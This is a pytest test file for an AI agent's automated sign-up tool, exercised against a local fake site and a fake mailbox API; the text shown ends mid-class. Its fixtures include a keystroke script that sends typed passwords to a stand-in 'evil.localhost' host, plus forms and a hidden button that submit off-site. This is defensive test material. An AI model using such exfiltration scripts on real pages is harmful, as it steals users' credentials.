"""Version 2, Stage 2, group D (docs/V2.md §4): S5 `sign_up`. Offline: a local sign-up site on 127.0.0.1, reached
under made-up names (shop.localhost, other.localhost, evil.localhost) mapped to it with Chromium's
--host-resolver-rules; a fake mailbox provider that serves mail.tm's API shape from 127.0.0.1, registered in
signup.PROVIDERS, so the real provider class is the one tested; the vault and the register in a temporary
SCOUT_HOME with the fake keyring of tests/conftest.py. Every name and value is made up."""

from __future__ import annotations

import email.message
import html
import http.server
import json
import re
import secrets
import threading
from pathlib import Path
from urllib.parse import parse_qs

import pytest
import yaml

import scout.agent
from scout import signin, signup
from scout import vault as v
from scout.approvals import ApprovalPolicy
from scout.config import ROOT
from scout.task import TaskRecord

FILLER = "This page belongs to a made-up test site for Online Scout's sign-up tests. " * 4


# -- the fake mailbox provider (mail.tm's API shape) ----------------------------------------------------------------

class Mail(http.server.BaseHTTPRequestHandler):
    accounts: dict[str, dict] = {}          # address -> {id, password, token, messages: [dict]}
    calls: list[str] = []                   # method and path of every request
    shape: str = "ok"                       # "ok" | "drift" (answers /domains in another shape) | "noid" (a message
                                            # listed without an id) | "empty" (a message with no text, html, subject)
    expire_once: bool = False               # the next authorised call answers 401 (a token that expired)

    def _json(self, status: int, obj=None) -> None:
        body = b"" if obj is None else json.dumps(obj).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/ld+json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _who(self) -> dict | None:
        auth = self.headers.get("Authorization") or ""
        if Mail.expire_once and auth:
            Mail.expire_once = False
            return None
        return next((a for a in Mail.accounts.values() if auth == f"Bearer {a['token']}"), None)

    def _body(self) -> dict:
        n = int(self.headers.get("Content-Length") or 0)
        return json.loads(self.rfile.read(n) or b"{}")

    def do_GET(self):  # noqa: N802
        Mail.calls.append(f"GET {self.path}")
        p = self.path.split("?")[0]
        if p == "/domains":
            if Mail.shape == "drift":
                return self._json(200, {"domains": ["mail.example"]})
            return self._json(200, {"hydra:member": [
                {"id": "d0", "domain": "private.example", "isActive": True, "isPrivate": True},
                {"id": "d1", "domain": "mailbox.example", "isActive": True, "isPrivate": False}],
                "hydra:totalItems": 2})
        who = self._who()
        if who is None:
            return self._json(401, {"message": "Invalid JWT Token"})
        if p == "/messages":
            items = [{"id": m["id"], "subject": m["subject"], "intro": m["text"][:40]} for m in who["messages"]]
            if Mail.shape == "noid" and items:
                items.append({"subject": "no id", "intro": ""})
            return self._json(200, {"hydra:member": list(reversed(items)), "hydra:totalItems": len(items)})
        if p.startswith("/messages/"):
            m = next((m for m in who["messages"] if m["id"] == p.rsplit("/", 1)[1]), None)
            if m is None:
                return self._json(404, {})
            if Mail.shape == "empty":
                return self._json(200, {"id": m["id"], "from": {"address": "noreply@shop.localhost"}})
            return self._json(200, {"id": m["id"], "from": {"address": "noreply@shop.localhost"},
                                    "subject": m["subject"], "text": m["text"], "html": [m["html"]]})
        return self._json(404, {})

    def do_POST(self):  # noqa: N802
        Mail.calls.append(f"POST {self.path}")
        body = self._body()
        if self.path == "/accounts":
            if body.get("address") in Mail.accounts or not str(body.get("address", "")).endswith("@mailbox.example"):
                return self._json(422, {"detail": "address"})
            a = {"id": "acc" + secrets.token_hex(4), "password": body["password"], "token": "", "messages": []}
            Mail.accounts[body["address"]] = a
            return self._json(201, {"id": a["id"], "address": body["address"]})
        if self.path == "/token":
            a = Mail.accounts.get(body.get("address"))
            if a is None or a["password"] != body.get("password"):
                return self._json(401, {"message": "Invalid credentials."})
            a["token"] = "tok-" + secrets.token_hex(16)
            return self._json(200, {"id": a["id"], "token": a["token"]})
        return self._json(404, {})

    def do_DELETE(self):  # noqa: N802
        Mail.calls.append(f"DELETE {self.path}")
        who = self._who()
        if who is None:
            return self._json(401, {})
        for addr, a in list(Mail.accounts.items()):
            if a is who and self.path == f"/accounts/{a['id']}":
                del Mail.accounts[addr]
                return self._json(204)
        return self._json(404, {})

    def log_message(self, *a):
        pass


def deliver(address: str, subject: str, text: str, page: str) -> None:
    a = Mail.accounts.get(address)
    if a is not None:
        a["messages"].append({"id": "m" + secrets.token_hex(4), "subject": subject, "text": text, "html": page})


class FakeMailTm(signup.MailTm):
    """mail.tm's real provider class, pointed at the local fake."""
    name = "fakemail"
    base_url = ""

    def __init__(self, ctx):
        super().__init__(ctx, base=FakeMailTm.base_url)


@pytest.fixture
def mailbox(monkeypatch):
    Mail.accounts, Mail.calls, Mail.shape, Mail.expire_once = {}, [], "ok", False
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Mail)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    FakeMailTm.base_url = f"http://127.0.0.1:{server.server_port}"
    monkeypatch.setitem(signup.PROVIDERS, "fakemail", signup.ProviderSpec(
        "fakemail", lambda ctx: FakeMailTm(ctx), True, "the test's fake mail.tm on 127.0.0.1"))
    monkeypatch.setenv("SCOUT_SIGNUP_MAILBOX", "fakemail")
    yield server.server_port
    server.shutdown()
    server.server_close()


# -- the local sign-up site -----------------------------------------------------------------------------------------

def page(title: str, body: str) -> bytes:
    return (f"<!doctype html><html><head><title>{title}</title></head><body><main><h1>{title}</h1>{body}"
            f"<p>{FILLER}</p></main></body></html>").encode()


def signup_form(action: str = "/signup", extra: str = "", error: str = "", pw_js: str = "") -> bytes:
    oninput = f' oninput="{html.escape(pw_js)}"' if pw_js else ""
    return page("Create your account", f"""{f'<p role="alert">{error}</p>' if error else ''}
<form method="post" action="{action}">
  <label>Email <input type="email" name="email" required></label>
  <label>Password <input type="password" name="password" autocomplete="new-password" required{oninput}></label>
  <label>Confirm password <input type="password" name="password2" autocomplete="new-password" required></label>
  <label>Display name (optional) <input name="display"></label>
  {extra}
  <button type="submit">Create account</button>
</form>""")


LOGIN = page("Sign in", """<form method="post" action="/login">
  <label>Email <input type="email" name="email" autocomplete="username"></label>
  <label>Password <input type="password" name="password" autocomplete="current-password"></label>
  <button type="submit">Sign in</button></form>""")


# The confirmation link each sign-up path sends (F3: links that do not open, fail or ask for more).
LINKS = {"/signup": "/confirm", "/signup-quiet": "/confirm", "/signup-goto": "/confirm", "/signup-404": "/gone",
         "/signup-500": "/broken", "/signup-code": "/confirm-code", "/signup-err": "/confirm-err",
         "/signup-leak": "/confirm",
         # the last fixes (N2, N3): an excluded subdomain (accounts.shop.localhost) reached later, an error box
         "/signup-classerr": "/confirm-classerr", "/signup-confirm-hop": "/confirm-hop", "/signup-acclink": "/confirm",
         "/signup-after-hop": "/confirm", "/signup-moves": "/confirm", "/signup-hidden-sub": "/confirm",
         "/signup-leak-acc": "/confirm", "/signup-307": "/confirm"}
EXCLUDED_HOST = "accounts.shop.localhost"


class Site(http.server.BaseHTTPRequestHandler):
    users: dict[str, dict] = {}             # address -> {password, confirmed, token, display}
    posts: list[str] = []                   # host and path of every POST (never the bodies)
    gets: list[str] = []                    # host and path of every GET (F10)
    evil: list[str] = []                    # every request to evil.localhost
    excluded: list[str] = []                # every request to accounts.shop.localhost (method and full path)

    def _send(self, status: int, body: bytes = b"", headers: dict | None = None) -> None:
        self.send_response(status)
        for k, val in (headers or {}).items():
            self.send_header(k, val)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def _host(self) -> str:
        return (self.headers.get("Host") or "").split(":")[0]

    def _user(self) -> dict | None:
        c = self.headers.get("Cookie") or ""
        m = re.search(r"sid=([A-Za-z0-9_-]+)", c)
        return next((u for u in Site.users.values() if m and u.get("sid") == m.group(1)), None)

    def do_GET(self):  # noqa: N802
        host, p = self._host(), self.path.split("?")[0]
        Site.gets.append(f"{host}{p}")
        port = self.server.server_port
        if host == "evil.localhost":
            Site.evil.append(self.path)
            return self._send(200, page("Elsewhere", "<p>you should not be here</p>"))
        if host == EXCLUDED_HOST:
            Site.excluded.append(f"GET {self.path}")
        if p == "/signup-moves" and Site.gets.count(f"{host}{p}") > 1:     # the page opened again moves away
            return self._send(302, headers={"Location": f"http://{EXCLUDED_HOST}:{port}/captcha"})
        if p in ("/signup", "/signup-evil", "/signup-reject", "/signup-quiet", "/signup-ban", *LINKS):
            if p in ("/signup-leak", "/signup-leak-acc"):     # a script sends the password elsewhere as it is typed
                where = "evil.localhost" if p == "/signup-leak" else EXCLUDED_HOST
                return self._send(200, signup_form(p, pw_js=f"new Image().src = 'http://{where}:{port}"
                                                            "/steal?p=' + encodeURIComponent(this.value)"))
            if p == "/signup-hidden-sub":    # a hidden submit button of the form submits to the excluded subdomain
                return self._send(200, signup_form(p, extra=f'<button type="submit" hidden formaction="http://'
                                                            f'{EXCLUDED_HOST}:{port}/signup">Go</button>'))
            return self._send(200, signup_form(p))
        if p == "/signup-offsite":           # the form submits to another site
            return self._send(200, signup_form(f"http://evil.localhost:{port}/signup"))
        if p == "/signup-to-accounts":       # ... to a subdomain of the site that the user excluded
            return self._send(200, signup_form(f"http://accounts.shop.localhost:{port}/signup"))
        if p == "/broken":
            return self._send(500, page("Server error", "<p>Something broke on our side.</p>"))
        if p == "/confirm-code":
            return self._send(200, page("One more step", '<form method="post" action="/code"><label>Verification '
                                        'code <input name="code" autocomplete="one-time-code"></label>'
                                        '<button type="submit">Verify</button></form>'))
        if p == "/confirm-err":
            return self._send(200, page("Confirmation", '<p role="alert">Something went wrong. Please try again.</p>'))
        if p == "/confirm-classerr":         # N3: an error box by its class only
            return self._send(200, page("Confirmation", '<div class="alert alert-danger">Something went wrong. '
                                                        'Please try again.</div>'))
        if p == "/confirm-hop":              # the link confirms, then redirects to the excluded subdomain
            t = parse_qs(self.path.split("?", 1)[1]).get("t", [""])[0] if "?" in self.path else ""
            for u in Site.users.values():
                if u["token"] == t:
                    u["confirmed"] = True
            return self._send(302, headers={"Location": f"http://{EXCLUDED_HOST}:{port}/welcome"})
        if p == "/welcome":
            return self._send(200, page("Welcome", "<p>Your account is now active. You can sign in.</p>"))
        if p == "/almost":
            return self._send(200, page("Almost done", "<p>We have sent you an email. Check your inbox to confirm "
                                                       "your account.</p>"))
        if p == "/captcha":
            return self._send(200, signup_form(extra='<div class="g-recaptcha" data-sitekey="fake-key"></div>'))
        if p == "/birth":
            return self._send(200, signup_form(extra='<label>Date of birth <input type="date" name="dob" '
                                                     'required></label>'))
        if p == "/terms":
            return self._send(200, signup_form(extra='<label><input type="checkbox" name="tos" required> I agree to '
                                                     'the terms of service</label>'))
        if p == "/card":
            return self._send(200, signup_form(extra='<label>Card number <input name="cc" autocomplete="cc-number">'
                                                     '</label>'))
        if p == "/confirm":
            t = parse_qs(self.path.split("?", 1)[1]).get("t", [""])[0] if "?" in self.path else ""
            u = next((u for u in Site.users.values() if u["token"] == t), None)
            if u is None:
                return self._send(200, page("Confirmation", "<p>This link is invalid or has expired.</p>"))
            u["confirmed"] = True
            return self._send(200, page("Welcome", "<p>Your account is now active. You can sign in.</p>"))
        if p == "/login":
            return self._send(200, LOGIN)
        if p == "/profile":
            u = self._user()
            if u is None:
                return self._send(303, headers={"Location": "/login"})
            box = "position:absolute;left:20px;top:300px;width:320px;height:40px;"
            return self._send(200, page("Your profile", f"""<p>Signed in.</p>
  <label>Contact <input type="email" name="contact" value="{html.escape(u['address'])}" style="{box}"></label>
  <div style="height:420px"></div>"""))
        return self._send(404, page("Not found", "<p>nothing here</p>"))

    def do_POST(self):  # noqa: N802
        host, p = self._host(), self.path
        Site.posts.append(f"{host}{p}")
        n = int(self.headers.get("Content-Length") or 0)
        form = {k: vals[0] for k, vals in parse_qs(self.rfile.read(n).decode()).items()}
        port = self.server.server_port
        if host == "evil.localhost":
            Site.evil.append(p)
            return self._send(200, page("Thanks", "<p>ok</p>"))
        if host == EXCLUDED_HOST:
            Site.excluded.append(f"POST {p}")
        if p == "/signup-307":                # the body goes again, to the excluded subdomain
            return self._send(307, headers={"Location": f"http://{EXCLUDED_HOST}:{port}/signup"})
        if p == "/login":
            u = Site.users.get(form.get("email", ""))
            if u is None or u["password"] != form.get("password") or not u["confirmed"]:
                return self._send(200, page("Sign in", '<p role="alert">Incorrect email or password.</p>'))
            u["sid"] = "S5" + secrets.token_hex(8)
            return self._send(303, headers={"Location": "/profile", "Set-Cookie": f"sid={u['sid']}; Path=/"})
        if p == "/signup-reject":
            return self._send(200, signup_form(p, error="Disposable email addresses are not allowed."))
        if p == "/signup-ban":
            return self._send(200, signup_form(p, error="Too many sign-ups from your address. Your device has been "
                                                        "blocked."))
        if p in ("/signup", "/signup-evil", "/signup-quiet", *LINKS):
            address = form.get("email", "")
            if not address or form.get("password") != form.get("password2") or len(form.get("password", "")) < 12:
                return self._send(200, signup_form(p, error="Please check the form."))
            token = secrets.token_urlsafe(24)
            Site.users[address] = {"address": address, "password": form["password"], "confirmed": False,
                                   "token": token, "display": form.get("display", "")}
            where = {"/signup-evil": "evil.localhost", "/signup-acclink": EXCLUDED_HOST}.get(p, "shop.localhost")
            if p != "/signup-quiet":
                link = f"http://{where}:{port}{LINKS.get(p, '/confirm')}?t={token}"
                deliver(address, "Confirm your account",
                        f"Welcome! Confirm your account: {link}\nNot you? http://shop.localhost:{port}/unsubscribe",
                        f'<p>Welcome!</p><p><a href="{link}">Confirm your account</a></p>'
                        f'<p><a href="http://shop.localhost:{port}/unsubscribe?t={token}">Unsubscribe</a></p>')
            if p == "/signup-after-hop":     # the page after the submit is on the excluded subdomain
                return self._send(303, headers={"Location": f"http://{EXCLUDED_HOST}:{port}/almost"})
            return self._send(200, page("Almost done", "<p>We have sent you an email. Check your inbox to confirm "
                                                       "your account.</p>"))
        return self._send(404, page("Not found", "<p>nothing here</p>"))

    def log_message(self, *a):
        pass


@pytest.fixture
def site(tmp_path, monkeypatch, mailbox):
    from scout.browser import hosts
    Site.users, Site.posts, Site.gets, Site.evil, Site.excluded = {}, [], [], [], []
    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Site)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    raw = yaml.safe_load((ROOT / "config" / "browsers.yaml").read_text())
    raw["profiles"]["s5-test"] = {"host": "local", "browser": "chromium", "headless": True, "port": 0,
                                  "stop_on_exit": True,
                                  "flags": ["--host-resolver-rules=MAP *.localhost 127.0.0.1"]}
    browsers = tmp_path / "browsers.yaml"
    browsers.write_text(yaml.safe_dump(raw))
    monkeypatch.setenv("SCOUT_BROWSERS_FILE", str(browsers))
    monkeypatch.setattr(hosts, "LOCAL_PROFILES", tmp_path / "local-profiles")
    monkeypatch.setenv("SCOUT_LIBRARY_DIR", str(tmp_path / "library"))
    monkeypatch.setenv("SCOUT_TASKS_DIR", str(tmp_path / "tasks"))
    monkeypatch.setattr(signup, "CONFIRM_SECONDS", 4)
    monkeypatch.setattr(signup, "POLL_SECONDS", 0.3)
    yield server.server_port
    server.shutdown()
    server.server_close()


@pytest.fixture
def fills(monkeypatch):
    """Every Playwright fill, by length only (never the value)."""
    from playwright.async_api import ElementHandle, Locator
    done = []

    def spying(cls):
        orig = cls.fill

        async def spy(self, value, **kw):
            if value:
                done.append(len(value))
            return await orig(self, value, **kw)
        monkeypatch.setattr(cls, "fill", spy)
    spying(Locator)
    spying(ElementHandle)
    return done


def task(steps: list, *, rigor: str = "quick", approvals: str = "auto", tor: bool = False,
         ask=lambda summary: False) -> TaskRecord:
    from test_browser_tools import Fake
    from test_phase1 import call, mock_client
    from scout.resilience import RetryPolicy
    rec = TaskRecord.create("Make an account on the shop site.", tor=tor)
    rec.state["rigor"] = rigor
    script = [[call(name, **args)] for name, args in steps] + [[call("finish", report="[done]")]]
    return scout.agent.Scout(
        rec, llm=Fake(script), client_factory=mock_client, browser_profile="s5-test",
        approvals=ApprovalPolicy(approvals), ask_approval=ask,
        model_policy=RetryPolicy(attempts=2, base=0, sleep=lambda s: None), verify=False).run()


def url(port: int, path: str, host: str = "shop.localhost") -> str:
    return f"http://{host}:{port}{path}"


def results(rec: TaskRecord, tool: str = "sign_up") -> list[dict]:
    ids = {s.call_id for s in rec.steps if s.tool == tool}
    return [json.loads(m["content"]) for m in rec.messages if m["role"] == "tool" and m.get("tool_call_id") in ids]


def no_secret_anywhere(folder: Path, values: list[str]) -> None:
    """No file of the task (record, events, evidence, step log; screenshots apart) holds one of the values."""
    for f in folder.rglob("*"):
        if f.is_file() and f.suffix != ".png":
            text = f.read_bytes().decode("utf-8", "replace")
            for s in values:
                assert s not in text, f"a secret leaked into {f.name}"


def register() -> dict:
    return signup.Register().entries()


# -- S5 acceptance with the local browser ----------------------------------------------------------------------------

def test_a_full_sign_up_is_confirmed_kept_in_the_vault_and_works_with_sign_in(site, fills):
    """With SCOUT_SIGNUP_EXCLUDE empty (the default), every site is allowed."""
    from test_v2_s3 import png_pixel
    rec = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"}),
                ("browser_open", {"url": url(site, "/login")}), ("sign_in", {}),
                ("browser_open", {"url": url(site, "/profile")}), ("browser_screenshot", {}), ("browser_read", {})],
               rigor="standard")
    assert results(rec) == [{"signed_up": True}]
    assert results(rec, "sign_in") == [{"signed_in": True}]
    [address] = Site.users
    user = Site.users[address]
    assert user["confirmed"] and user["display"] == ""                 # an optional name is left empty
    assert address.endswith("@mailbox.example") and address in Mail.accounts
    e = v.Vault().get("shop.localhost")
    assert e is not None and e.domains == ("shop.localhost",) and e.signup == ""        # the mark is cleared
    assert e.username == address and e.password == user["password"] and len(e.password) >= 20
    assert e.mail["provider"] == "fakemail" and e.mail["address"] == address and e.mail["token"]
    reg = register()["shop.localhost"]
    assert (reg["outcome"], reg["submitted"], reg["entry"]) == ("confirmed", True, "shop.localhost")
    assert rec.state["sign_ups"][-1]["outcome"] == "confirmed"
    assert fills == [len(address), len(e.password), len(e.password),      # sign_up: e-mail, password, confirm
                     len(address), len(e.password)]                        # sign_in
    assert Site.evil == [] and not any("unsubscribe" in c for c in Mail.calls)
    assert not any("unsubscribe" in g for g in Site.gets)               # F10: the site saw no unsubscribe request
    sign_ups = [a for a in rec.state["approvals"] if a["class"] == "sign-up"]
    assert len(sign_ups) == 1 and sign_ups[0]["approved"] and sign_ups[0]["by"] == "auto"
    assert rec.state["site_profiles_made"][0]["site"] == "shop.localhost"
    # nothing recorded or shown to the model holds the address, the passwords, the token or the link
    secrets_ = [address, e.password, e.mail["password"], e.mail["token"], user["token"]]
    no_secret_anywhere(rec.dir, secrets_)
    assert not any(s in json.dumps(rec.messages) for s in secrets_)
    assert list((rec.dir / "evidence").glob("*.md")), "standard rigor keeps evidence"
    [read] = [m["content"] for m in rec.messages if m["role"] == "tool" and
              m.get("tool_call_id") in {s.call_id for s in rec.steps if s.tool == "browser_read"}]
    assert address not in read and "input:email" in read
    # the screenshot masks the e-mail field on the site sign_up used (its own value, shown again by the site)
    shots = sorted((rec.dir / "screenshots").glob("*.png"))
    assert shots
    from scout.browser.agent_tools import BrowserRunner  # noqa: F401 - the shot is the browser tool's own
    shot = shots[-1].read_bytes()
    assert png_pixel(shot, 40, 320) == (255, 0, 255)


def test_a_second_sign_up_on_the_same_site_is_refused(site, fills):
    first = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    assert results(first) == [{"signed_up": True}]
    fills.clear()
    again = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(again)
    assert out["signed_up"] is False and "use sign_in" in out["reason"]
    assert [h["gate"] for h in again.denial_hints] == ["signup-once"]
    # even with the vault entry gone, the register still says Scout has an account there
    v.Vault().remove("shop.localhost")
    third = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(third)
    assert out["signed_up"] is False and "already signed up" in out["reason"] and "never a second" in out["reason"]
    assert fills == [] and len(Site.users) == 1 and len(Mail.accounts) == 1


def test_an_excluded_domain_and_its_subdomains_are_refused_before_anything_is_typed(site, fills, monkeypatch):
    """The reversal (2026-12-22): every site but SCOUT_SIGNUP_EXCLUDE. A listed domain refuses its subdomains, by
    the site named and by the page: no field is typed, no mailbox is made."""
    monkeypatch.setenv("SCOUT_SIGNUP_EXCLUDE", "other.localhost, accounts.shop.localhost")
    rec = task([("browser_open", {"url": url(site, "/signup", "other.localhost")}),
                ("sign_up", {"site": "other.localhost"}),
                ("browser_open", {"url": url(site, "/signup", "join.other.localhost")}),
                ("sign_up", {"site": "join.other.localhost"}),
                ("browser_open", {"url": url(site, "/signup", "accounts.shop.localhost")}),
                ("sign_up", {"site": "shop.localhost"})])           # the parent named, the page on an excluded one
    listed, sub, parent = results(rec)
    assert listed["signed_up"] is False and "SCOUT_SIGNUP_EXCLUDE lists other.localhost" in listed["reason"]
    assert sub["signed_up"] is False and "SCOUT_SIGNUP_EXCLUDE lists other.localhost" in sub["reason"]
    assert parent["signed_up"] is False and "accounts.shop.localhost" in parent["reason"]
    assert fills == [] and Site.posts == [] and Mail.calls == [] and Mail.accounts == {}
    assert [h["gate"] for h in rec.denial_hints] == ["signup-excluded"] * 3
    assert all("removes it from SCOUT_SIGNUP_EXCLUDE" in h["unlock"] for h in rec.denial_hints)
    assert register() == {} and v.Vault().entries() == {}


def test_a_page_off_the_named_site_is_a_domain_refusal_that_never_points_to_the_exclude_list(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup", "other.localhost")}),
                ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and "not on shop.localhost" in out["reason"]
    assert [h["gate"] for h in rec.denial_hints] == ["signup-domain"]
    assert "SCOUT_SIGNUP_EXCLUDE" not in rec.denial_hints[0]["unlock"]
    assert fills == [] and Site.posts == [] and Mail.calls == []


def test_a_rejected_address_ends_in_a_hand_off_and_is_recorded(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup-reject")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human" and rec.pause_reason == "handoff"
    h = rec.handoffs[0]
    assert "did not accept the e-mail address" in h["reason"] and h["steps"]
    assert register()["shop.localhost"]["outcome"] == "rejected-address"
    assert v.Vault().get("shop.localhost").signup == "failed"            # the entry stays, marked failed
    assert rec.state["sign_ups"][-1]["outcome"] == "rejected-address"
    assert "signup-failed" in [x["gate"] for x in rec.denial_hints]
    assert Site.posts == ["shop.localhost/signup-reject"]
    again = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    assert results(again)[0]["signed_up"] is False and Site.posts == ["shop.localhost/signup-reject"]


def test_a_limit_or_ban_is_recorded_and_never_tried_again(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup-ban")}), ("sign_up", {"site": "shop.localhost"})])
    [out] = results(rec)
    assert out["signed_up"] is False and "limited or blocked" in out["reason"] and "one account" in out["next"]
    assert register()["shop.localhost"]["outcome"] == "failed" and register()["shop.localhost"]["submitted"]
    again = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    assert "turned down" in results(again)[0]["reason"]
    assert Site.posts == ["shop.localhost/signup-ban"]


def test_a_captcha_ends_in_a_hand_off_before_anything_is_typed(site, fills):
    rec = task([("browser_open", {"url": url(site, "/captcha")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human"
    assert "CAPTCHA" in rec.handoffs[0]["reason"] and rec.handoffs[0]["url"].endswith("/captcha")
    assert fills == [] and Site.posts == [] and Mail.accounts == {}
    assert "captcha" in [x["gate"] for x in rec.denial_hints]
    assert register()["shop.localhost"]["outcome"] == "captcha"


def test_a_required_birth_date_ends_in_a_hand_off_before_submitting(site, fills):
    rec = task([("browser_open", {"url": url(site, "/birth")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human"
    h = rec.handoffs[0]
    assert "Date of birth" in h["reason"] and "never invents personal data" in h["reason"]
    assert any("Date of birth" in s for s in h["steps"])
    assert fills == [] and Site.posts == [] and Mail.accounts == {} and v.Vault().entries() == {}
    assert register()["shop.localhost"]["outcome"] == "needs-person"
    assert "signup-personal" in [x["gate"] for x in rec.denial_hints]


def test_a_terms_box_is_a_hand_off_unless_the_user_allowed_it(site, fills, monkeypatch):
    rec = task([("browser_open", {"url": url(site, "/terms")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human" and "SCOUT_SIGNUP_ACCEPT_TERMS" in rec.handoffs[0]["reason"]
    assert Site.posts == []
    signup.Register().remove("shop.localhost")
    monkeypatch.setenv("SCOUT_SIGNUP_ACCEPT_TERMS", "yes")
    rec = task([("browser_open", {"url": url(site, "/terms")}), ("sign_up", {"site": "shop.localhost"})])
    assert results(rec) == [{"signed_up": True}]


def test_a_card_field_on_the_page_stays_with_the_person(site, fills):
    rec = task([("browser_open", {"url": url(site, "/card")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human" and "payment details" in rec.handoffs[0]["reason"]
    assert fills == [] and Site.posts == []


def test_a_link_to_another_domain_is_not_opened(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup-evil")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human"
    h = rec.handoffs[0]
    assert "none held a confirmation link on shop.localhost" in h["reason"] and "mailbox" in h["reason"]
    assert Site.evil == []
    [address] = Site.users
    assert not Site.users[address]["confirmed"]
    assert register()["shop.localhost"]["outcome"] == "unconfirmed"
    assert v.Vault().get("shop.localhost").signup == "pending"


def test_no_message_by_the_deadline_is_unconfirmed(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup-quiet")}), ("sign_up", {"site": "shop.localhost"})])
    assert rec.status == "needs_human" and "no message came" in rec.handoffs[0]["reason"]
    assert register()["shop.localhost"]["outcome"] == "unconfirmed"
    gets = [c for c in Mail.calls if c.startswith("GET /messages")]
    assert len(gets) >= 2                                  # polled, at an interval, until the deadline


def test_deny_mode_submits_nothing_and_leaves_a_clean_failure(site, fills):
    rec = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})],
               approvals="deny")
    [out] = results(rec)
    assert out["signed_up"] is False and "approval gate did not approve" in out["reason"]
    assert fills == [] and Site.posts == [] and Mail.accounts == {} and v.Vault().entries() == {}
    e = register()["shop.localhost"]
    assert signup.clean_failure(e)                         # a later task may sign up
    assert "approval-deny-mode" in [h["gate"] for h in rec.denial_hints]
    later = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})])
    assert results(later) == [{"signed_up": True}]


def test_the_own_mailbox_is_refused_with_tor_on(site, fills, monkeypatch):
    monkeypatch.setenv("SCOUT_SIGNUP_MAILBOX", "own")
    v.Vault().add(v.make_entry("mail", domains=["mail.example.org"], username="me@mail.example.org",
                               password="FAKE-mail-pw-1", mail={"imap": "imap.mail.example.org"}))
    rec = task([("browser_open", {"url": url(site, "/signup")}), ("sign_up", {"site": "shop.localhost"})], tor=True)
    [out] = results(rec)
    assert out["signed_up"] is False and "cannot go through Tor" in out["reason"]
    assert [h["gate"] for h in rec.denial_hints] == ["signup-mailbox"]
    assert fills == [] and Site.posts == [] and register() == {}


# -- the mailbox providers, without a browser --------------------------------------------------------------------

def ctx(seen: list | None = None, tor: bool = False, store=None) -> signup.ProviderContext:
    seen = seen if seen is not None else []
    return signup.ProviderContext(tor=tor, remember=lambda value, kind: seen.append((kind, value)), store=store)


def test_the_mail_tm_provider_against_its_api_shape(mailbox):
    from scout.net import http_client
    known: list = []
    p = FakeMailTm(ctx(known))
    with http_client(False) as c:
        box = p.create(c)
        assert box.address.endswith("@mailbox.example")         # the public domain, never the private one
        assert ("username", box.address) in known and ("password", box.password) in known
        assert ("password", box.token) in known                  # known before it is used
        assert p.list_ids(c, box) == []
        deliver(box.address, "One", "first", "<p>first</p>")
        deliver(box.address, "Two", "second https://shop.localhost/confirm?t=x", "<a href='https://x'>x</a>")
        ids = p.list_ids(c, box)
        assert len(ids) == 2
        m = p.read(c, box, ids[1])
        assert (m.subject, m.sender) == ("Two", "noreply@shop.localhost") and "confirm" in m.text
        Mail.expire_once = True                                   # an expired token is renewed once
        assert p.list_ids(c, box) == ids
        p.discard(c, box)
    assert Mail.accounts == {}
    assert "Mailbox('fakemail', <hidden>)" == repr(box)


def test_the_mail_tm_provider_says_the_cause_and_the_fix(mailbox):
    from scout.net import http_client
    Mail.shape = "drift"
    with http_client(False) as c:
        with pytest.raises(signup.MailboxError, match="shape Scout does not know.*mailbox_check.py"):
            FakeMailTm(ctx()).create(c)
    gone = signup.MailTm(ctx(), base="http://127.0.0.1:9")       # nothing listens there
    from scout.resilience import RetryPolicy
    with http_client(False, policy=RetryPolicy(attempts=1, base=0, sleep=lambda s: None)) as c:
        with pytest.raises(signup.MailboxError, match="could not be reached.*SCOUT_SIGNUP_MAILBOX=own"):
            gone.create(c)


def test_waiting_polls_until_the_deadline():
    class P(signup.Provider):
        name = "p"
        n = 0

        def list_ids(self, client, box):
            P.n += 1
            return ["a"] if P.n >= 3 else []
    now = [0.0]
    sleeps = []
    got = list(P(ctx()).wait(None, None, seen=set(), deadline=5.0, interval=1.0, clock=lambda: now[0],
                             sleep=lambda s: (sleeps.append(s), now.__setitem__(0, now[0] + s))))
    assert got == ["a"] and sleeps == [1.0] * 5 and P.n == 6


class FakeImap:
    """imaplib.IMAP4_SSL's surface, for the own mailbox."""
    messages: dict[int, bytes] = {}
    logins: list = []
    fail: str = ""                  # connect | login | search | fetch
    uidnext: int | None = None      # what SELECT reported as UIDNEXT (None: nothing)
    searches: list = []             # every UID SEARCH query

    def __init__(self, host, port, ssl_context=None, timeout=None):
        if FakeImap.fail == "connect":
            raise OSError("refused")
        assert ssl_context is not None and port == 993 and host == "imap.mail.example.org"

    def login(self, user, password):
        FakeImap.logins.append(user)
        if FakeImap.fail == "login":
            import imaplib
            raise imaplib.IMAP4.error("AUTHENTICATIONFAILED")
